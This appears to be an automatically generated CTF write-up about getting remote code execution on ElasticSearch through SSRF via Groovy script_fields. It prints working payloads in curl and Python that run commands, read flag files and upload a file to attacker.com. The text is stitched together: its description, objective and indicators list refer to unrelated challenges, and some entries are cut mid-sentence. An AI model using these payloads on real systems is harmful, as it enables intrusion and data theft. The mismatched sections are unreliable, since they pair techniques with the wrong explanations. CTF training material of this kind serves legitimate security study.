# CTF Web - Advanced Server-Side Techniques (Part 2) - ElasticSearch Groovy script fields RCE via SSRF (VolgaCTF 2017)

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-821C822C3DD78186`
> Repository: ljagiello/ctf-skills
> Original path: ctf-web/server-side-advanced-2.md
> Source: https://github.com/ljagiello/ctf-skills/blob/b616f89fcc3ffe8a40fbb086429a3db2a3df0b32/ctf-web/server-side-advanced-2.md#ssrf-to-docker-api-rce-chain-h7ctf-2025
> License: MIT
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `ssrf`
**Platform:** CTF Skills
**Difficulty:** 

## Description

(list0r): PHP parse_url() and curl interpret URLs with multiple @ symbols differently. The URL http://what:ever@127.0.0.1:80@allowed.host/path causes PHP to see host = allowed.host (passing a CIDR/domain whitelist check), while curl resolves to 127.0.0.1:80 (treating the second @ as literal), achieving SSRF to localhost.

## Concept

(list0r): PHP parse_url() and curl interpret URLs with multiple @ symbols differently. The URL http://what:ever@127.0.0.1:80@allowed.host/path causes PHP to see host = allowed.host (passing a CIDR/domain whitelist check), while curl resolves to 127.0.0.1:80 (treating the second @ as literal), achieving SSRF to localhost.

## Objective

Apply the documented Session Cookie Forgery via Timestamp-Seeded PRNG (CyberSecurityRumble 2016) technique when a challenge shows the same pattern.

## Validation Notes

Extracted from a public technique handbook; not independently reproduced or executed in a challenge environment.

## Indicators

- (Moby Dock): Web app with SSRF vulnerability exposes unauthenticated Docker daemon API on port 2375. Chain SSRF through an internal proxy endpoint to relay POST requests and achiev
- SSRF to Docker API RCE Chain (H7CTF 2025)
- Castor XML Unmarshaller without mapping file trusts xsi:type attributes, allowing arbitrary Java class instantiation.
- Castor XML Deserialization via xsi:type Polymorphism (Atlas HTB)
- Apache's ErrorDocument directive with expression syntax reads files at the Apache level, bypassing PHP engine disable.
- Apache ErrorDocument Expression File Read (Zero HTB)
- PHP code blocks a specific input value via string equality check, then interpolates the input into a filesystem path. Path normalization bypasses the string check while resolving t
- SQLite File Path Traversal to Bypass String Equality (Codegate 2013)
- Hibernate Query Language blocks subqueries. Bypass by exploiting character encoding mismatch between HQL parser and underlying database (H2):
- HQL Injection via Non-Breaking Space (HackIM 2016)
- When file inclusion uses base64-encoded filenames as parameters:
- Base64-Encoded Path Traversal (Sharif CTF 2016)
- On Windows, files with long names have auto-generated 8.3 short name aliases. When a blacklist checks the full filename, the short name bypasses the filter.
- Windows 8.3 Short Filename Path Traversal Bypass (Tokyo Westerns 2016)
- PHP's parse_url() treats the @ symbol as a userinfo delimiter, interpreting everything before @ as credentials and everything after as the host. This enables URL validation bypass.
- URL parse url() @ Symbol Bypass (EKOPARTY CTF 2016)
- (pixelshop): PHP include() appends .php extension (no null byte on modern PHP). Upload is restricted to valid images (.png). Use zip:// wrapper to include PHP code from inside a ZI
- PHP zip:// Wrapper LFI via PNG/ZIP Polyglot (PlaidCTF 2016)
- (SBBS): Flask app renders 404 error messages using render_template_string() with the request URL interpolated. Error pages only appear for localhost requests. Chain XSS → localhost
- XSS to SSTI Chain via Flask Error Pages (SECUINSIDE 2016)
- (Illuminati): INSERT query with two injectable fields (subject: 40-char limit, message: unlimited). Chain injections across both fields to bypass the length restriction.
- INSERT INTO Dual-Field SQLi Column Shift (CyberSecurityRumble 2016)
- (Illuminati): Session cookies constructed as random_int-user_id, where random_int is seeded by the user's last login timestamp. Extract the admin's timestamp via SQLi, reproduce th
- Session Cookie Forgery via Timestamp-Seeded PRNG (CyberSecurityRumble 2016)
- (list0r): PHP parse_url() and curl interpret URLs with multiple @ symbols differently. The URL http://what:ever@127.0.0.1:80@allowed.host/path causes PHP to see host = allowed.host
- SSRF via parse url/curl URL Parsing Discrepancy (33C3 CTF 2016)
- (pdfmaker): When pdflatex runs with write18 in restricted mode (only whitelisted commands like mpost allowed), exploit mpost's -tex flag to specify an alternative TeX processor — s
- LaTeX RCE via mpost Restricted write18 Bypass (33C3 CTF 2016)
- When SSRF reaches an internal ElasticSearch instance (default port 9200), Groovy scripting in script_fields enables remote code execution. ElasticSearch versions before 5.0 allowed
- ElasticSearch Groovy script fields RCE via SSRF (VolgaCTF 2017)

## Tools

curl, wget, docker, file, python

## Phases

### analysis: Recognize ElasticSearch Groovy script fields RCE via SSRF (VolgaCTF 2017)

When SSRF reaches an internal ElasticSearch instance (default port 9200), Groovy scripting in script_fields enables remote code execution. ElasticSearch versions before 5.0 allowed inline Groovy scripts by default.

### exploitation: ElasticSearch Groovy script fields RCE via SSRF (VolgaCTF 2017)

Apply the documented elasticsearch groovy script fields rce via ssrf (volgactf 2017) technique with challenge-specific parameters and inspect the result.

```bash
# SSRF payload to ElasticSearch internal API
curl 'http://localhost:9200/_search' -d '{
  "script_fields": {
    "exec": {
      "script": "java.lang.Math.class.forName(\"java.lang.Runtime\").getRuntime().exec(\"id\").getText()"
    }
  }
}'

# Read a specific file
curl 'http://localhost:9200/_search' -d '{
  "script_fields": {
    "read": {
      "script": "new java.io.File(\"/flag.txt\").text"
    }
  }
}'

# For blind RCE, exfiltrate via curl upload
curl 'http://localhost:9200/_search' -d '{
  "script_fields": {
    "exfil": {
      "script": "java.lang.Math.class.forName(\"java.lang.Runtime\").getRuntime().exec(\"curl --upload-file /flag attacker.com:4042\").getText()"
    }
  }
}'
```

### analysis: ElasticSearch Groovy script fields RCE via SSRF (VolgaCTF 2017) (implementation 2)

Apply the documented elasticsearch groovy script fields rce via ssrf (volgactf 2017) technique with challenge-specific parameters and inspect the result.

```python
import requests
import urllib.parse

es_payload = '{"script_fields":{"exec":{"script":"new java.io.File(\\"/flag.txt\\").text"}}}'
ssrf_url = f"http://localhost:9200/_search?source={urllib.parse.quote(es_payload)}&source_content_type=application/json"

# Through SSRF endpoint
r = requests.get(f"http://target/fetch?url={urllib.parse.quote(ssrf_url)}")
print(r.text)
```

## Source

- Repository: `ljagiello/ctf-skills`
- Path: `ctf-web/server-side-advanced-2.md`
- Commit: `b616f89fcc3ffe8a40fbb086429a3db2a3df0b32`
- URL: https://github.com/ljagiello/ctf-skills/blob/b616f89fcc3ffe8a40fbb086429a3db2a3df0b32/ctf-web/server-side-advanced-2.md#ssrf-to-docker-api-rce-chain-h7ctf-2025
- Source: https://github.com/ljagiello/ctf-skills/blob/b616f89fcc3ffe8a40fbb086429a3db2a3df0b32/ctf-web/server-side-advanced-2.md
- Source: https://github.com/ljagiello/ctf-skills/blob/b616f89fcc3ffe8a40fbb086429a3db2a3df0b32/ctf-web/server-side-advanced-2.md#castor-xml-deserialization-via-xsitype-polymorphism-atlas-htb
- Source: https://github.com/ljagiello/ctf-skills/blob/b616f89fcc3ffe8a40fbb086429a3db2a3df0b32/ctf-web/server-side-advanced-2.md#apache-errordocument-expression-file-read-zero-htb
- Source: https://github.com/ljagiello/ctf-skills/blob/b616f89fcc3ffe8a40fbb086429a3db2a3df0b32/ctf-web/server-side-advanced-2.md#sqlite-file-path-traversal-to-bypass-string-equality-codegate-2013
- Source: https://github.com/ljagiello/ctf-skills/blob/b616f89fcc3ffe8a40fbb086429a3db2a3df0b32/ctf-web/server-side-advanced-2.md#hql-injection-via-non-breaking-space-hackim-2016
- Source: https://github.com/ljagiello/ctf-skills/blob/b616f89fcc3ffe8a40fbb086429a3db2a3df0b32/ctf-web/server-side-advanced-2.md#base64-encoded-path-traversal-sharif-ctf-2016
- Source: https://github.com/ljagiello/ctf-skills/blob/b616f89fcc3ffe8a40fbb086429a3db2a3df0b32/ctf-web/server-side-advanced-2.md#windows-83-short-filename-path-traversal-bypass-tokyo-westerns-2016
- Source: https://github.com/ljagiello/ctf-skills/blob/b616f89fcc3ffe8a40fbb086429a3db2a3df0b32/ctf-web/server-side-advanced-2.md#url-parse-url-symbol-bypass-ekoparty-ctf-2016
- Source: https://github.com/ljagiello/ctf-skills/blob/b616f89fcc3ffe8a40fbb086429a3db2a3df0b32/ctf-web/server-side-advanced-2.md#php-zip-wrapper-lfi-via-pngzip-polyglot-plaidctf-2016
- Source: https://github.com/ljagiello/ctf-skills/blob/b616f89fcc3ffe8a40fbb086429a3db2a3df0b32/ctf-web/server-side-advanced-2.md#xss-to-ssti-chain-via-flask-error-pages-secuinside-2016
- Source: https://github.com/ljagiello/ctf-skills/blob/b616f89fcc3ffe8a40fbb086429a3db2a3df0b32/ctf-web/server-side-advanced-2.md#insert-into-dual-field-sqli-column-shift-cybersecurityrumble-2016
- Source: https://github.com/ljagiello/ctf-skills/blob/b616f89fcc3ffe8a40fbb086429a3db2a3df0b32/ctf-web/server-side-advanced-2.md#session-cookie-forgery-via-timestamp-seeded-prng-cybersecurityrumble-2016
- Source: https://github.com/ljagiello/ctf-skills/blob/b616f89fcc3ffe8a40fbb086429a3db2a3df0b32/ctf-web/server-side-advanced-2.md#ssrf-via-parse-urlcurl-url-parsing-discrepancy-33c3-ctf-2016
- Source: https://github.com/ljagiello/ctf-skills/blob/b616f89fcc3ffe8a40fbb086429a3db2a3df0b32/ctf-web/server-side-advanced-2.md#latex-rce-via-mpost-restricted-write18-bypass-33c3-ctf-2016
- Source: https://github.com/ljagiello/ctf-skills/blob/b616f89fcc3ffe8a40fbb086429a3db2a3df0b32/ctf-web/server-side-advanced-2.md#elasticsearch-groovy-script-fields-rce-via-ssrf-volgactf-2017

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
